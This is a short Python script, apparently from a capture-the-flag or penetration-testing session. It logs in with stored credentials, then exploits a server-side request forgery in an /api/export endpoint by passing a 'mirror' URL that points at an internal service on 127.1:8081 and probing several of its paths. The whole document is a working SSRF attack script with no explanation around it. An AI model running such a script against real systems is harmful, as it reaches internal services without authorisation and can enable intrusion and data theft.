from h import S, txt
import json
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
def ssrf(url):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":url}),{"Content-Type":"application/json"})
    return st, txt(bd)
for c in ["/url","/api/url","/health"]:
    print(c, ssrf("http://127.1:8081"+c))
